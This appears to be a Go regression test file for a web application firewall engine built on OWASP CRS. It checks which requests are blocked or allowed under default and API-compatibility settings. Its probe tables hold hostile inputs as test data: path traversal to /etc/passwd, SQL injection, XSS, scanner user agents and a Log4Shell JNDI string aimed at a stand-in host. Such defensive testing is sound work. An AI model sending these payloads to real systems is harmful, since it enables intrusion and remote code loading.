package wafengine

import (
	"context"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"testing"

	"github.com/evumi/berth/internal/core"
	"github.com/evumi/berth/internal/wafwire"
)

// The regression table for what OWASP CRS blocks, and what it must not block, under Berth's
// defaults (block mode, paranoia 1, threshold 5). It runs real requests through the engine in
// process. Upgrading the bundled CRS shows up here as a changed row, not as a surprise in
// production: update a row only after reading why the rule set moved.

func coverageEngine(t *testing.T, apiCompat bool) (*Engine, core.WAFProfile) {
	t.Helper()
	plat := core.DefaultWAFPlatform()
	plat.Enabled = true
	s := core.DefaultWAFSettings()
	s.Production.Enabled = true
	s.Production.Mode = "block"
	s.APICompat = apiCompat
	p := *core.EffectiveWAF(plat, s, core.EnvProduction, nil)
	e := New("test", 2)
	t.Cleanup(e.Close)
	if failed, err := e.Configure(context.Background(), []core.WAFProfile{p}); err != nil || len(failed) != 0 {
		t.Fatalf("configure: %v %+v", err, failed)
	}
	return e, p
}

type probe struct {
	name, method, uri, body string
	headers                 map[string]string // overrides; Content-Type is set for requests with a body
	want                    string            // "allow" or "block"
}

func (pr probe) request(profile string) wafwire.Request {
	r := wafwire.Request{ProfileID: profile, Method: pr.method, URI: pr.uri, Protocol: "HTTP/1.1", Host: "example.com", ClientIP: "203.0.113.7",
		Headers: http.Header{"User-Agent": {"Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"}, "Accept": {"*/*"}}}
	if r.Method == "" {
		r.Method = "GET"
	}
	if pr.body != "" {
		r.Body = []byte(pr.body)
		r.Headers.Set("Content-Type", "application/json")
		// The edge forwards the client's headers; a body without a length is CRS rule 920180.
		r.Headers.Set("Content-Length", strconv.Itoa(len(pr.body)))
	}
	for k, v := range pr.headers {
		r.Headers.Set(k, v)
	}
	return r
}

func runProbes(t *testing.T, e *Engine, p core.WAFProfile, probes []probe) {
	t.Helper()
	for _, pr := range probes {
		t.Run(pr.name, func(t *testing.T) {
			v, err := e.Inspect(context.Background(), pr.request(p.ID))
			if err != nil {
				t.Fatal(err)
			}
			if v.Action != pr.want {
				t.Fatalf("action=%s want=%s rules=%+v", v.Action, pr.want, v.Matches)
			}
		})
	}
}

// The classic probes. CRS catches these on its own at paranoia 1, so Berth needs no rule of its
// own for them; if a CRS upgrade stops catching one, this fails.
func TestCRSBlocksClassicProbes(t *testing.T) {
	e, p := coverageEngine(t, false)
	runProbes(t, e, p, []probe{
		{name: "sqlmap user agent", uri: "/", headers: map[string]string{"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"}, want: "block"},
		{name: "nikto user agent", uri: "/", headers: map[string]string{"User-Agent": "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:001)"}, want: "block"},
		{name: ".env", uri: "/.env", want: "block"},
		{name: ".git config", uri: "/.git/config", want: "block"},
		{name: "backup file", uri: "/site.bak", want: "block"},
		{name: "sql dump", uri: "/dump.sql", want: "block"},
		{name: "path traversal", uri: "/download?file=" + url.QueryEscape("../../../../etc/passwd"), want: "block"},
		{name: "SQL injection", uri: "/items?id=" + url.QueryEscape("1' OR '1'='1"), want: "block"},
		{name: "XSS", uri: "/search?q=" + url.QueryEscape("<script>alert(1)</script>"), want: "block"},
		{name: "Log4Shell", uri: "/", headers: map[string]string{"X-Api-Version": "${jndi:ldap://203.0.113.9/a}"}, want: "block"},
	})
}

// Coraza's SecRxPreFilter (3.8.1) lets these through: for a pattern like s(?:\d+elect|leep) it
// looks for "select" or "sleep" first and skips s1elect. An engine option that is meant to save
// work only has to keep this table blocked.
func TestCRSBlocksWhatALiteralFilterWouldSkip(t *testing.T) {
	e, p := coverageEngine(t, false)
	runProbes(t, e, p, []probe{
		{name: "PHP setting (933120)", uri: "/?v=" + url.QueryEscape("yac.enable=1"), want: "block"},
		{name: "PHP number overflow (942220)", uri: "/?v=2.2250738585072011e-308", want: "block"},
		{name: "session fixation (943120)", uri: "/?cfsid=123", want: "block"},
	})
}

// Legitimate traffic that must keep passing, with api_compat off as well as on.
func TestCRSAllowsOrdinaryTraffic(t *testing.T) {
	for _, compat := range []bool{false, true} {
		t.Run(map[bool]string{false: "api_compat off", true: "api_compat on"}[compat], func(t *testing.T) {
			e, p := coverageEngine(t, compat)
			runProbes(t, e, p, []probe{
				{name: "page", uri: "/", want: "allow"},
				{name: "query", uri: "/items?page=2&sort=name", want: "allow"},
				{name: "JSON POST", method: "POST", uri: "/api/items", body: `{"name":"widget","qty":3}`, want: "allow"},
				{name: "form POST", method: "POST", uri: "/login", body: "user=ann&pass=secret", headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, want: "allow"},
				{name: "OPTIONS", method: "OPTIONS", uri: "/api/items", want: "allow"},
			})
		})
	}
}

// W1: CRS refuses PUT/PATCH/DELETE (911100, 5 points, the default threshold) and every body
// content type outside six. api_compat is the switch that lifts both, and only those.
func TestAPICompat(t *testing.T) {
	json := `{"name":"widget"}`
	cases := func(want string) []probe {
		return []probe{
			{name: "PUT json", method: "PUT", uri: "/api/items/1", body: json, want: want},
			{name: "PATCH json", method: "PATCH", uri: "/api/items/1", body: json, want: want},
			{name: "DELETE", method: "DELETE", uri: "/api/items/1", want: want},
			{name: "POST text/plain", method: "POST", uri: "/api/echo", body: "hello world", headers: map[string]string{"Content-Type": "text/plain"}, want: want},
			{name: "POST octet-stream", method: "POST", uri: "/api/blob", body: "\x01\x02\x03abc", headers: map[string]string{"Content-Type": "application/octet-stream"}, want: want},
			{name: "POST ndjson", method: "POST", uri: "/api/bulk", body: `{"a":1}`, headers: map[string]string{"Content-Type": "application/x-ndjson"}, want: want},
			{name: "POST json:api with charset", method: "POST", uri: "/api/items", body: json, headers: map[string]string{"Content-Type": "application/vnd.api+json; charset=utf-8"}, want: "allow"}, // since CRS 4.30
			{name: "PATCH merge-patch", method: "PATCH", uri: "/api/items/1", body: json, headers: map[string]string{"Content-Type": "application/merge-patch+json"}, want: want},
		}
	}
	t.Run("off blocks them", func(t *testing.T) {
		e, p := coverageEngine(t, false)
		runProbes(t, e, p, cases("block"))
	})
	t.Run("on lets them through", func(t *testing.T) {
		e, p := coverageEngine(t, true)
		runProbes(t, e, p, cases("allow"))
	})
	t.Run("on keeps the rest of the rule set", func(t *testing.T) {
		e, p := coverageEngine(t, true)
		runProbes(t, e, p, []probe{
			{name: "TRACE", method: "TRACE", uri: "/", want: "block"},
			{name: "CONNECT", method: "CONNECT", uri: "/", want: "block"},
			{name: "PUT with SQL injection", method: "PUT", uri: "/api/items/1?x=" + url.QueryEscape("1' OR '1'='1"), body: json, want: "block"},
			{name: "text/plain with XSS", method: "POST", uri: "/api/echo", body: "<script>alert(1)</script>", headers: map[string]string{"Content-Type": "text/plain"}, want: "block"},
			{name: "unlisted content type", method: "POST", uri: "/api/x", body: "x", headers: map[string]string{"Content-Type": "application/x-evil"}, want: "block"},
			{name: "DELETE of .env", method: "DELETE", uri: "/.env", want: "block"},
		})
	})
	// Known limit, not an endorsement: Coraza reads a body of a content type it has no parser for
	// as urlencoded, so each line becomes an argument name and CRS 921150 (CR/LF in a name,
	// critical) blocks any multi-line text, octet-stream or ndjson body on its own. api_compat
	// lifts the content-type rule (920420) only; a path that really takes multi-line bodies
	// excludes 921150 for ARGS_NAMES, as docs/WAF.md says.
	t.Run("multi-line bodies need a 921150 exclusion", func(t *testing.T) {
		multi := probe{name: "text lines", method: "POST", uri: "/api/echo", body: "line one\nline two\n", headers: map[string]string{"Content-Type": "text/plain"}}
		e, p := coverageEngine(t, true)
		multi.want = "block"
		runProbes(t, e, p, []probe{multi})
		plat := core.DefaultWAFPlatform()
		plat.Enabled = true
		s := core.DefaultWAFSettings()
		s.Production.Enabled, s.Production.Mode, s.APICompat = true, "block", true
		s.Exclusions = []core.WAFExclusion{{RuleID: 921150, PathPrefix: "/api/echo", Target: "ARGS_NAMES"}}
		xp := *core.EffectiveWAF(plat, s, core.EnvProduction, nil)
		if failed, err := e.Configure(context.Background(), []core.WAFProfile{xp}); err != nil || len(failed) != 0 {
			t.Fatal(err, failed)
		}
		multi.want = "allow"
		runProbes(t, e, xp, []probe{multi})
	})
	t.Run("log mode only records", func(t *testing.T) {
		e, p := coverageEngine(t, false)
		lp := p
		lp.Block = false
		lp.ID = strings.Repeat("a", 64)
		if _, err := e.Configure(context.Background(), []core.WAFProfile{lp}); err != nil {
			t.Fatal(err)
		}
		v, err := e.Inspect(context.Background(), probe{method: "PUT", uri: "/api/items/1", body: json}.request(lp.ID))
		if err != nil || v.Action != "log" {
			t.Fatalf("v=%+v err=%v", v, err)
		}
	})
}
